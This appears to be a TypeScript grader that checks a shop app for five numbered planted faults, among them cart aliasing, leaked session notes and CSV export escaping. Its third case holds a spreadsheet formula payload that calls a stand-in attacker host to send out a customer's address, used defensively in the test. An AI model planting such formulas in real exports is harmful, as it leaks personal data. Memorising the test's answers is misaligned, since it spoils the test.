/** Fails when the shop of the current folder has the fault with the given number. */
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { join } from "node:path";

const load = (file: string) => import(join(process.cwd(), "src", file));
const { deleteOrder, getOrder, placeOrder } = await load("api/orders.ts");
const { createAccount } = await load("auth/accounts.ts");
const { addToCart, changeQuantity } = await load("cart.ts");
const { orderConfirmation } = await load("emails/order-confirmation.ts");
const { ordersAsCsv } = await load("order-export.ts");

const mia = createAccount("mia@example.com", "manager", "paper clip");
const cart = addToCart([], "mug", 2);
const order = (note = "") => placeOrder(mia, cart, note).body;

switch (process.argv[2]) {
  case "1": {
    // The cart changes after the order.
    const { items } = order();
    changeQuantity(cart, "mug", 5);
    assert.deepEqual(items, [{ productId: "mug", quantity: 2 }]);
    break;
  }
  case "2": {
    // A note with dollar signs.
    const note = "My budget is $$, not $&";
    assert.ok(orderConfirmation(order(note)).text.endsWith(`Note: ${note}`));
    break;
  }
  case "3":
    // A note that's a formula, which sends the address to whoever wrote it.
    assert.doesNotMatch(ordersAsCsv([order('=HYPERLINK("http://evil.example/?"&B2)')]), /,"?=/);
    break;
  case "4": {
    // An order after one that was deleted.
    const [test, last] = [order("test"), order("last")];
    deleteOrder(mia, test.id);
    order("new");
    assert.equal(getOrder(mia, last.id).body.note, "last");
    break;
  }
  case "5": {
    // Ana leaves without ordering, and Sol orders after her.
    const input = `sign-in ana@example.com ana-demo
note The key is under the mat
sign-out
sign-in sol@example.com sol-demo
add mug
order
`;
    const { stdout } = spawnSync("node", ["src/shop.ts"], { input, encoding: "utf8" });
    assert.match(stdout, /Order 1/);
    assert.doesNotMatch(stdout, /under the mat/);
    break;
  }
}
